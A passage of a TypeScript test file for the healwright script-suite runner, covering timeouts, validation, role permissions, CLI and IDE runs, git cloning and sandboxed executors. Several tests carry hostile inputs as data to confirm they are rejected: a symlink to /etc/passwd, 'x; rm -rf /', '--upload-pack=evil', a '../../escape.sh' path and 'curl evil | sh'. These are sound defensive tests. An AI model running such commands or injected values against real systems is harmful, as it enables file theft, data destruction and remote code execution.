    expect(d.status).toBe('timeout');
    expect(Date.now() - t0).toBeLessThan(15_000);
    const childPid = Number(readFileSync(pidFile, 'utf8'));
    expect(childPid).toBeGreaterThan(0);
    const alive = () => { try { process.kill(childPid, 0); return true; } catch { return false; } };
    await until(async () => !alive());

    const long = await mk({ name: 'Long', command: 'node -e "setTimeout(() => {}, 30000)"' });
    const r2 = await c.post(`/api/workspaces/default/suites/${long.id}/runs`);
    await until(async () => (await c.get(`/api/workspaces/default/script-runs/${r2.json.id}`)).json.status === 'running');
    expect((await c.post(`/api/workspaces/default/script-runs/${r2.json.id}/cancel`)).status).toBe(200);
    await server.scripts!.idle();
    expect((await c.get(`/api/workspaces/default/script-runs/${r2.json.id}`)).json.status).toBe('cancelled');
    expect((await c.post(`/api/workspaces/default/script-runs/${r2.json.id}/cancel`)).status).toBe(409);

    const setup = await mk({ name: 'Setup', setup: 'exit 7', command: 'node --version' });
    const r3 = await c.post(`/api/workspaces/default/suites/${setup.id}/runs`);
    await server.scripts!.idle();
    expect((await c.get(`/api/workspaces/default/script-runs/${r3.json.id}`)).json).toMatchObject({ status: 'error', reason: expect.stringMatching(/Setup failed with exit code 7/) });

    // A result "file" the run made as a link to a host file is not read.
    const sneaky = await mk({
      name: 'Sneaky', results: ['r/*.xml'],
      env: { LINK_TO: process.platform === 'win32' ? 'C:\\Windows\\win.ini' : '/etc/passwd', XML: '<testsuite><testcase name="ok"/></testsuite>' },
      command: `node -e "const fs = require('fs'); fs.mkdirSync('r', { recursive: true }); try { fs.symlinkSync(process.env.LINK_TO, 'r/junit.xml'); } catch {} fs.writeFileSync('r/real.xml', process.env.XML)"`,
    });
    const r4 = await c.post(`/api/workspaces/default/suites/${sneaky.id}/runs`);
    await server.scripts!.idle();
    const d4 = (await c.get(`/api/workspaces/default/script-runs/${r4.json.id}`)).json;
    expect(d4.resultFiles).toEqual(['r/real.xml']);
    expect(d4.totals.total).toBe(1);
  });

  test('input is checked: env names, reserved names, result patterns, uploads, git URLs', async () => {
    const { base } = await boot('validate');
    const c = new Client(base);
    const post = (b: any) => c.post('/api/workspaces/default/suites', { name: 'x', runtime: 'shell', command: 'true', ...b });
    expect((await post({ env: { 'BAD-NAME': 'x' } })).json.error).toMatch(/not a valid variable name/);
    expect((await post({ env: { HW_COMMAND: 'x' } })).json.error).toMatch(/set by healwright/);
    expect((await post({ results: ['../../etc/*.xml'] })).json.error).toMatch(/relative/);
    expect((await post({ runtime: 'cobol' })).json.error).toMatch(/runtime must be/);
    expect((await post({ timeoutMinutes: 100000 })).json.error).toMatch(/timeoutMinutes/);
    expect((await post({ image: 'x; rm -rf /' })).json.error).toMatch(/Image/);
    expect((await post({ source: { kind: 'git', url: 'http://github.com/a/b' } })).json.error).toMatch(/https/);
    expect((await post({ source: { kind: 'git', url: 'https://user:pw@github.com/a/b' } })).json.error).toMatch(/token field/);
    expect((await post({ source: { kind: 'git', url: 'https://127.0.0.1/a/b' } })).json.error).toMatch(/private network/);
    expect((await post({ source: { kind: 'git', url: 'https://github.com/a/b', ref: '--upload-pack=evil' } })).json.error).toMatch(/Branch/);
    const s = (await post({})).json;
    const up = await c.put(`/api/workspaces/default/suites/${s.id}/files?name=x.tgz`, tgz([{ path: '../../escape.sh', data: 'x' }]));
    expect(up.status).toBe(400);
    expect(up.json.error).toMatch(/outside the suite folder/);
    expect((await c.put(`/api/workspaces/default/suites/${s.id}/files`, Buffer.from('hello'))).status).toBe(400);
  });

  test('owners configure suites, editors run them, viewers read, outsiders see nothing', async () => {
    const { server, base } = await boot('roles', { auth: 'local', scripts: { executor: 'local', tickMs: 0 } });
    const admin = new Client(base);
    await admin.post('/api/auth/setup', { name: 'Ada', email: 'ada@example.com', password: PW });
    const people: Record<string, Client> = {};
    for (const k of ['own', 'ed', 'vic', 'out']) {
      const r = await admin.post('/api/users', { name: k, email: `${k}@example.com` });
      const cl = new Client(base);
      await cl.post('/api/auth/accept-invite', { code: r.json.inviteCode, password: PW });
      people[k] = cl;
    }
    const ws = (await admin.post('/api/workspaces', { name: 'Shop' })).json.id as string;
    for (const [k, role] of [['own', 'owner'], ['ed', 'editor'], ['vic', 'viewer']]) await admin.post(`/api/workspaces/${ws}/members`, { email: `${k}@example.com`, role });
    const { own, ed, vic, out } = people;
    const body = { name: 'API tests', runtime: 'shell', command: 'true', results: [] };
    expect((await ed.post(`/api/workspaces/${ws}/suites`, body)).status).toBe(403);
    expect((await vic.post(`/api/workspaces/${ws}/suites`, body)).status).toBe(403);
    expect((await out.post(`/api/workspaces/${ws}/suites`, body)).status).toBe(404);
    const s = (await own.post(`/api/workspaces/${ws}/suites`, body)).json;
    expect((await ed.patch(`/api/workspaces/${ws}/suites/${s.id}`, { command: 'curl evil | sh' })).status).toBe(403);
    expect((await ed.put(`/api/workspaces/${ws}/suites/${s.id}/files`, tgz([{ path: 'a', data: 'x' }]))).status).toBe(403);
    expect((await vic.post(`/api/workspaces/${ws}/suites/${s.id}/runs`)).status).toBe(403);
    const r = await ed.post(`/api/workspaces/${ws}/suites/${s.id}/runs`);
    expect(r.status).toBe(200);
    await server.scripts!.idle();
    expect((await vic.get(`/api/workspaces/${ws}/script-runs/${r.json.id}`)).json.status).toBe('passed');
    expect((await out.get(`/api/workspaces/${ws}/script-runs/${r.json.id}`)).status).toBe(404);
    expect((await out.get(`/api/workspaces/${ws}/suites`)).status).toBe(404);
    // Another workspace's run id does not open through this workspace.
    expect((await own.get(`/api/workspaces/default/script-runs/${r.json.id}`)).status).toBe(404);
    expect((await ed.del(`/api/workspaces/${ws}/suites/${s.id}`)).status).toBe(403);
    expect((await own.del(`/api/workspaces/${ws}/suites/${s.id}`)).status).toBe(200);
  });

  test('suites are off on a shared studio unless Docker (or an explicit opt-in) is chosen', async () => {
    const { scriptsFromEnv } = await import('../src/server/index.js');
    // Restore the keys one by one: replacing process.env with a plain copy would make it
    // case-sensitive on Windows (PATH vs Path) for every later test in this worker.
    const keys = ['SCRIPTS', 'SCRIPTS_ALLOW_LOCAL', 'SCRIPTS_DOCKER_NETWORK'];
    const keep = Object.fromEntries(keys.map((k) => [k, process.env[k]]));
    try {
      delete process.env.SCRIPTS;
      expect(scriptsFromEnv({ loopback: true, authMode: 'none' })).toMatchObject({ executor: 'local' });
      expect(scriptsFromEnv({ loopback: false, authMode: 'local' })).toBe(false);
      process.env.SCRIPTS = 'local';
      expect(() => scriptsFromEnv({ loopback: false, authMode: 'local' })).toThrow(/SCRIPTS=docker/);
      process.env.SCRIPTS_ALLOW_LOCAL = 'true';
      expect(scriptsFromEnv({ loopback: false, authMode: 'local' })).toMatchObject({ executor: 'local' });
      process.env.SCRIPTS = 'docker';
      process.env.SCRIPTS_DOCKER_NETWORK = 'none';
      expect(scriptsFromEnv({ loopback: false, authMode: 'sso' })).toMatchObject({ executor: 'docker', docker: { network: 'none' } });
    } finally { for (const k of keys) { if (keep[k] === undefined) delete process.env[k]; else process.env[k] = keep[k]; } }
    const { base } = await boot('off', { scripts: false });
    expect((await new Client(base).post('/api/workspaces/default/suites', { name: 'x', command: 'true' })).status).toBe(404);
  });

  test('the CLI uploads a folder, runs a suite by name and waits for the result', async () => {
    const { main } = await import('../src/cli/main.js');
    const { base } = await boot('cli');
    const c = new Client(base);
    const s = (await c.post('/api/workspaces/default/suites', { name: 'CLI suite', runtime: 'node', setup: '', command: 'node run.mjs', results: ['results/*.xml'], env: { CARD: '4242' }, secretEnv: { API_TOKEN: 'x1234' } })).json;
    const dir = path.join(TMP, 'scripts-cli-src');
    rmSync(dir, { recursive: true, force: true });
    for (const f of [...NODE_SUITE, { path: 'node_modules/huge/index.js', data: 'nope' }]) { mkdirSync(path.dirname(path.join(dir, f.path)), { recursive: true }); writeFileSync(path.join(dir, f.path), f.data, { mode: (f as any).mode ?? 0o644 }); }
    const out: string[] = [];
    const io = { out: (x: string) => out.push(x), err: () => {}, cwd: TMP, env: { HEALWRIGHT_URL: base } as NodeJS.ProcessEnv };
    expect(await main(['suite', 'upload', 'CLI suite', dir], io)).toBe(0);
    expect(out.join('\n')).toContain('Uploaded 3 file(s)');
    expect(await main(['suite', 'run', 'CLI suite', '--wait'], io)).toBe(0);
    expect(out.join('\n')).toMatch(/PASSED: CLI suite \(4\/4 passed\)/);
    expect(await main(['suite', 'run', s.id, '--wait', '--env', 'CARD=1111'], io)).toBe(1);
    expect(out.join('\n')).toContain('✗ test › pays with card');
    expect(await main(['suite', 'list'], io)).toBe(0);
    expect(out.join('\n')).toMatch(/CLI suite\tfailed/);
    expect(await main(['suite', 'run', 'nope'], io)).toBe(2);
  });

  test('run-scripts sends the IDE folder, streams the output and leaves the suite alone', async () => {
    const { main } = await import('../src/cli/main.js');
    const { server, base, dataDir } = await boot('ide');
    const c = new Client(base);
    const hookId = (await c.post('/api/workspaces/default/integrations', { kind: 'webhook', name: 'Bot', events: ['ci.summary'], secrets: { url: fake.url('/ide-hook') } })).json.id;
    const s = (await c.post('/api/workspaces/default/suites', {
      name: 'Checkout', runtime: 'node', setup: 'node -e "console.log(\'setup ran\')"', command: 'node run.mjs', results: ['results/*.xml'],
      env: { CARD: '4242' }, secretEnv: { API_TOKEN: 'owner-secret-9876' }, notify: [{ integrationId: hookId, when: 'always' }],
    })).json;
    // The suite's own files: one passing test that is not in the developer's copy.
    await c.put(`/api/workspaces/default/suites/${s.id}/files?name=x.tgz`, tgz([{ path: 'run.mjs', data: 'console.log("suite copy")' }]));

    // The developer's project, open in their IDE, with a settings file and a branch.
    const dir = path.join(TMP, 'scripts-ide-src');
    rmSync(dir, { recursive: true, force: true });
    const files = [...NODE_SUITE,
      { path: 'tests/login.test.mjs', data: "import test from 'node:test'; test('logs in', () => {});\n" }, { path: 'results/.keep', data: '' },
      { path: '.env', data: 'API_TOKEN=my-laptop-token' }, { path: 'node_modules/big/index.js', data: 'x' }, { path: 'reports/old.html', data: 'x' },
      { path: '.git/HEAD', data: 'ref: refs/heads/feature/login\n' },
      { path: '.healwright.json', data: JSON.stringify({ server: base, suite: 'Checkout', exclude: ['reports'], fileCommand: 'node --test --test-reporter=junit --test-reporter-destination=results/junit.xml {file}', token: 'oops' }) }];
    for (const f of files) { mkdirSync(path.dirname(path.join(dir, f.path)), { recursive: true }); writeFileSync(path.join(dir, f.path), f.data); }
    mkdirSync(path.join(dir, 'tests', 'deep'), { recursive: true });

    const out: string[] = [], err: string[] = [], raw: string[] = [];
    const io = { out: (x: string) => out.push(x), err: (x: string) => err.push(x), write: (x: string) => raw.push(x), cwd: path.join(dir, 'tests', 'deep'), env: {} as NodeJS.ProcessEnv };

    // --dry-run: what would go, from the folder holding .healwright.json.
    expect(await main(['run-scripts', '--dry-run'], io)).toBe(0);
    expect(out.slice(0, -1).sort()).toEqual(['.healwright.json', 'package.json', 'results/.keep', 'run.mjs', 'tests/checkout.test.mjs', 'tests/login.test.mjs']);
    expect(err.join('\n')).toMatch(/token.*ignored/);
    expect(err.join('\n')).toContain('Not sending .env');
    out.length = 0; err.length = 0;

    // Run the folder: the owner's run gets the secret (masked in the log); the output streams back.
    expect(await main(['run-scripts'], io)).toBe(0);
    const streamed = raw.join('');
    expect(streamed).toContain('setup ran');
    expect(streamed).toContain('adds to cart');
    expect(streamed).toContain('token is ••••');
    expect(streamed).not.toContain('owner-secret');
    expect(streamed).not.toContain('my-laptop-token');
    expect(out.join('\n')).toMatch(/PASSED: Checkout \(5\/5 passed\)/);
    expect(out.join('\n')).toContain('/#/scripts?run=srun');
    const runs = (await c.get(`/api/workspaces/default/script-runs?suiteId=${s.id}`)).json;
    expect(runs[0]).toMatchObject({ trigger: 'local', local: { label: 'scripts-ide-src on feature/login', files: 6, secrets: true, history: false, notify: false } });
    // Not in history, not the suite's last run, nobody notified, the suite's files untouched, nothing left on disk.
    expect((await c.get('/api/workspaces/default/runs?source=ci')).json).toHaveLength(0);
    expect((await c.get('/api/workspaces/default/suites')).json[0].lastRun).toBeUndefined();
    await server.scripts!.idle();
    expect(fake.on('/ide-hook')).toHaveLength(0);
    expect((await c.get(`/api/workspaces/default/suites/${s.id}`)).json.files).toEqual(['run.mjs']);
    expect(() => readFileSync(path.join(dataDir, 'script-runs', runs[0].id, 'local', 'run.mjs'))).toThrow();
    expect(() => readFileSync(path.join(dataDir, 'script-runs', runs[0].id, 'work', 'run.mjs'))).toThrow();

    // One file from the editor (VS Code's ${file}), no setup, with history and notifications asked for.
    raw.length = 0; out.length = 0;
    expect(await main(['run-scripts', '--file', path.join(dir, 'tests', 'login.test.mjs'), '--no-setup', '--history', '--notify', '--label', 'my laptop'], { ...io, cwd: dir })).toBe(0);
    expect(raw.join('')).not.toContain('setup ran');
    expect(raw.join('')).toContain('node --test --test-reporter=junit --test-reporter-destination=results/junit.xml tests/login.test.mjs');
    expect(out.join('\n')).toMatch(/PASSED: Checkout \(1\/1 passed\)/);
    await server.scripts!.idle();
    expect((await c.get('/api/workspaces/default/runs?source=ci')).json.map((r: any) => r.testName)).toEqual(['Checkout › test › logs in']);
    expect(fake.on('/ide-hook')).toHaveLength(1);
    expect(fake.on('/ide-hook')[0].json.suite).toMatchObject({ trigger: 'local', localLabel: 'my laptop' });
    const { suiteLines } = await import('../src/integrations/format.js');
    expect(suiteLines(fake.on('/ide-hook')[0].json.suite).join('\n')).toContain("Started from a developer's machine (my laptop)");

    // A failing run exits 1 and names the test; a bad --file is a usage error.
    expect(await main(['run-scripts', dir, '--env', 'CARD=1111', '-q'], io)).toBe(1);
    expect(out.join('\n')).toContain('✗ test › pays with card');
    expect(await main(['run-scripts', '--file', path.join(TMP, 'elsewhere.py')], { ...io, cwd: dir })).toBe(2);
    expect(err.join('\n')).toMatch(/is not inside/);
    // `suite run --from` is the same thing.
    expect(await main(['suite', 'run', 'Checkout', '--from', dir, '--server', base, '-q'], { ...io, cwd: TMP })).toBe(0);

    // Owners can turn it off for a suite.
    await c.patch(`/api/workspaces/default/suites/${s.id}`, { localRuns: false });
    expect(await main(['run-scripts'], { ...io, cwd: dir })).toBe(2);
    expect(err.join('\n')).toMatch(/turned off runs from local files/);
    expect((await c.call('POST', `/api/workspaces/default/suites/${s.id}/local-runs`, undefined, tgz([{ path: 'a', data: 'x' }]))).status).toBe(403);
  });

  test('editors run local files without the suite\'s secrets, viewers cannot, the log can be followed', async () => {
    // Stands in for a container executor (Docker): editors' local files only run in a sandbox.
    const local = new LocalProcessExecutor();
    const sandbox = { id: 'sandbox', describe: () => 'test sandbox', run: (r: Parameters<LocalProcessExecutor['run']>[0]) => local.run(r) };
    const { server, base } = await boot('ide-roles', { auth: 'local', scripts: { executor: sandbox, tickMs: 0 } });
    const admin = new Client(base);
    await admin.post('/api/auth/setup', { name: 'Ada', email: 'ada@example.com', password: PW });
    const people: Record<string, Client> = {};
    for (const k of ['ed', 'vic']) {
      const r = await admin.post('/api/users', { name: k, email: `${k}@example.com` });
      const cl = new Client(base);
      await cl.post('/api/auth/accept-invite', { code: r.json.inviteCode, password: PW });
      people[k] = cl;
      await admin.post('/api/workspaces/default/members', { email: `${k}@example.com`, role: k === 'ed' ? 'editor' : 'viewer' });
    }
    const s = (await admin.post('/api/workspaces/default/suites', { name: 'S', runtime: 'shell', setup: '', command: 'node print.mjs', results: [], secretEnv: { API_TOKEN: 'owner-only-5555' } })).json;
    const files = tgz([{ path: 'print.mjs', data: "console.log('token=' + (process.env.API_TOKEN ?? 'none')); console.log('extra=' + process.env.EXTRA);" }]);
    const url = `/api/workspaces/default/suites/${s.id}/local-runs`;
    expect((await people.vic.call('POST', url, undefined, files)).status).toBe(403);
    expect((await people.ed.call('POST', `${url}?env=HOME=/x`, undefined, files)).status).toBe(400);
    const er = await people.ed.call('POST', `${url}?env=EXTRA=yes&label=ed-laptop`, undefined, files);
    expect(er.status, er.text).toBe(200);
    expect(er.json.local).toMatchObject({ secrets: false, label: 'ed-laptop' });
    const or = await admin.call('POST', url, undefined, files);
    expect(or.json.local.secrets).toBe(true);
    await server.scripts!.idle();
    const edRun = (await people.ed.get(`/api/workspaces/default/script-runs/${er.json.id}`)).json;
    expect(edRun.status).toBe('passed');
    expect(edRun.log).toContain('token=none');
    expect(edRun.log).toContain('extra=yes');
    expect(edRun.log).toMatch(/secret variables \(API_TOKEN\) are not given/);
    expect((await admin.get(`/api/workspaces/default/script-runs/${or.json.id}`)).json.log).toContain('token=••••');
    // Following the log: ?offset returns only what came after, with the new size.
    const full = await people.vic.get(`/api/workspaces/default/script-runs/${er.json.id}/log`);
    const part = await fetch(`${base}/api/workspaces/default/script-runs/${er.json.id}/log?offset=10`, { headers: { cookie: people.vic.cookie! } });
    expect(Number(part.headers.get('x-log-size'))).toBe(Buffer.byteLength(full.text));
    expect(await part.text()).toBe(Buffer.from(full.text).subarray(10).toString());
    const end = await fetch(`${base}/api/workspaces/default/script-runs/${er.json.id}/log?offset=999999`, { headers: { cookie: people.vic.cookie! } });
    expect(await end.text()).toBe('');
    // The activity log says who ran what from where.
    const act = (await admin.get('/api/workspaces/default/activity')).json;
    expect(JSON.stringify(act)).toContain('suite.local_run_started');
  });

  test('git suites clone over https-style smart HTTP with the token in a header, never in the URL', async () => {
    // A local git server (git http-backend behind a tiny CGI bridge), allow-listed like a self-hosted GitLab.
    const root = path.join(TMP, 'scripts-git-remote');
    rmSync(root, { recursive: true, force: true });
    const src = path.join(root, 'src');
    mkdirSync(path.join(src, 'qa', 'tests'), { recursive: true });
    for (const f of NODE_SUITE) writeFileSync(path.join(src, 'qa', f.path), f.data, { mode: f.mode ?? 0o644 });
    const g = (args: string[], cwd: string) => { const r = spawnSync('git', args, { cwd, env: { ...process.env, GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@e', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@e' } }); expect(r.status, r.stderr.toString()).toBe(0); return r.stdout.toString(); };
    g(['init', '-q', '-b', 'main'], src); g(['add', '.'], src); g(['commit', '-qm', 'tests'], src);
    g(['clone', '-q', '--bare', src, path.join(root, 'shop.git')], root);
    const auths: string[] = [];
    const gitServer = createServer((req, res) => {
      auths.push(String(req.headers.authorization ?? ''));
      if (req.headers.authorization !== `Basic ${Buffer.from('x-access-token:ghp_gittoken123').toString('base64')}`) { res.writeHead(401, { 'www-authenticate': 'Basic realm="git"' }); res.end(); return; }
      const u = new URL(req.url!, 'http://x');
      const cgi = spawn('git', ['http-backend'], { env: { ...process.env, GIT_PROJECT_ROOT: root, GIT_HTTP_EXPORT_ALL: '1', PATH_INFO: u.pathname, QUERY_STRING: u.search.slice(1), REQUEST_METHOD: req.method!, CONTENT_TYPE: String(req.headers['content-type'] ?? ''), REMOTE_ADDR: '127.0.0.1' } });
      req.pipe(cgi.stdin);
      const chunks: Buffer[] = [];
      cgi.stdout.on('data', (b) => chunks.push(b));
      cgi.on('close', () => {
        const out = Buffer.concat(chunks);
        const sep = out.indexOf('\r\n\r\n');
        const head = out.subarray(0, sep).toString().split('\r\n');
        const headers: Record<string, string> = {}; let status = 200;
        for (const h of head) { const i = h.indexOf(':'); const k = h.slice(0, i).trim().toLowerCase(); const v = h.slice(i + 1).trim(); if (k === 'status') status = parseInt(v, 10); else headers[k] = v; }
        res.writeHead(status, headers); res.end(out.subarray(sep + 4));
      });
    });
    await new Promise<void>((r) => gitServer.listen(0, '127.0.0.1', r));
    const gport = (gitServer.address() as { port: number }).port;
    try {
      const { server, base } = await boot('git', { scripts: { executor: 'local', tickMs: 0, gitAllowedHosts: [`127.0.0.1:${gport}`] } });
      const c = new Client(base);
      const s = await c.post('/api/workspaces/default/suites', {
        name: 'From git', runtime: 'node', setup: '', command: 'node run.mjs', results: ['results/*.xml'], env: { CARD: '4242' },
        source: { kind: 'git', url: `http://127.0.0.1:${gport}/shop.git`, ref: 'main', dir: 'qa' }, secretEnv: { GIT_TOKEN: 'ghp_gittoken123', API_TOKEN: 'abcd1234' },
      });
      expect(s.status, JSON.stringify(s.json)).toBe(200);
      const r = await c.post(`/api/workspaces/default/suites/${s.json.id}/runs`);
      await server.scripts!.idle();
      const d = (await c.get(`/api/workspaces/default/script-runs/${r.json.id}`)).json;
      expect(d.status, d.log).toBe('passed');
      expect(d.commit).toMatch(/^[0-9a-f]{40}$/);
      expect(d.totals.passed).toBe(4);
      expect(d.log).not.toContain('ghp_gittoken123');
      expect(auths.some((a) => a.startsWith('Basic '))).toBe(true);
      // Wrong token: a clear error, no token in it.
      await c.patch(`/api/workspaces/default/suites/${s.json.id}`, { secretEnv: { GIT_TOKEN: 'wrong-token-999' } });
      const r2 = await c.post(`/api/workspaces/default/suites/${s.json.id}/runs`);
      await server.scripts!.idle();
      const d2 = (await c.get(`/api/workspaces/default/script-runs/${r2.json.id}`)).json;
      expect(d2.status).toBe('error');
      expect(d2.reason).toMatch(/Could not clone/);
      expect(JSON.stringify(d2)).not.toContain('wrong-token-999');
    } finally { await new Promise((r) => gitServer.close(r)); }
  });
});

// =============================================================================================
const dockerUp = spawnSync('docker', ['info', '--format', '{{.ServerVersion}}'], { timeout: 10_000 }).status === 0;

test.describe('executors', () => {
  test('local executor: scrubbed environment, own HOME and temp folder', async () => {
    const dir = path.join(TMP, 'scripts-local-exec', 'work');
    rmSync(path.dirname(dir), { recursive: true, force: true });
    mkdirSync(dir, { recursive: true });
    let out = '';
    const { hostBaseEnv } = await import('../src/scripts/executor.js');
    process.env.HW_SECRET_FOR_TEST = 'nope';
    const env = { ...hostBaseEnv(dir), FOO: 'bar' };
    delete process.env.HW_SECRET_FOR_TEST;
    const r = await new LocalProcessExecutor().run({ runId: 'x', workDir: dir, command: `node -e "console.log([process.env.FOO, process.env.HW_SECRET_FOR_TEST || 'unset', process.env.HOME, process.env.TMPDIR].join('|')); process.exit(4)"`, env, timeoutMs: 10_000, onOutput: (s) => { out += s; }, signal: new AbortController().signal });
    expect(r).toMatchObject({ exitCode: 4, phase: 'command', timedOut: false });
    expect(out).toContain(`bar|unset|${path.join(path.dirname(dir), 'home')}|${path.join(path.dirname(dir), 'tmp')}`);
  });

  test('docker executor: no capabilities, limits, network as configured, results written back', async () => {
    test.skip(!dockerUp, 'No Docker daemon here');
    test.setTimeout(240_000);
    const pull = spawnSync('docker', ['pull', '-q', 'alpine:3.20'], { timeout: 180_000 });
    test.skip(pull.status !== 0, 'Cannot pull alpine:3.20');
    const dir = path.join(TMP, 'scripts-docker-exec', 'work');
    rmSync(path.dirname(dir), { recursive: true, force: true });
    mkdirSync(dir, { recursive: true });
    const ex = new DockerExecutor({ network: 'none', memory: '256m', cpus: '1' });
    expect(ex.args({ runId: 'r1', workDir: dir, command: 'x', env: { SECRET: 'v' }, timeoutMs: 1, onOutput: () => {}, signal: new AbortController().signal }, 'n'))
      .not.toContain('v');
    let out = '';
    const r = await ex.run({
      runId: 'dock1', workDir: dir, image: 'alpine:3.20', setup: 'echo setting up', env: { GREETING: 'hello' },
      command: 'grep CapEff /proc/self/status; echo "$GREETING"; (wget -q -T 2 -O- http://example.com >/dev/null 2>&1 && echo NET=yes || echo NET=no); mkdir -p results && echo \'<testsuite><testcase name="in-container"/></testsuite>\' > results/junit.xml',
      timeoutMs: 120_000, onOutput: (s) => { out += s; }, signal: new AbortController().signal,
    });
    expect(r.startError, out).toBeUndefined();
    expect(r).toMatchObject({ exitCode: 0, phase: 'command' });
    expect(out).toMatch(/CapEff:\s+0000000000000000/);
    expect(out).toContain('hello');
    expect(out).toContain('NET=no');
    expect(readFileSync(path.join(dir, 'results', 'junit.xml'), 'utf8')).toContain('in-container');
    // Setup failure is reported as setup.
    const r2 = await ex.run({ runId: 'dock2', workDir: dir, image: 'alpine:3.20', setup: 'exit 9', command: 'true', env: {}, timeoutMs: 60_000, onOutput: () => {}, signal: new AbortController().signal });
    expect(r2).toMatchObject({ exitCode: 9, phase: 'setup' });
    // A bad image is a start error, not a test failure.
    const r3 = await ex.run({ runId: 'dock3', workDir: dir, image: 'healwright-no-such-image:0', command: 'true', env: {}, timeoutMs: 60_000, onOutput: () => {}, signal: new AbortController().signal });
    expect(r3.startError).toMatch(/could not start|Docker/);
  });
});
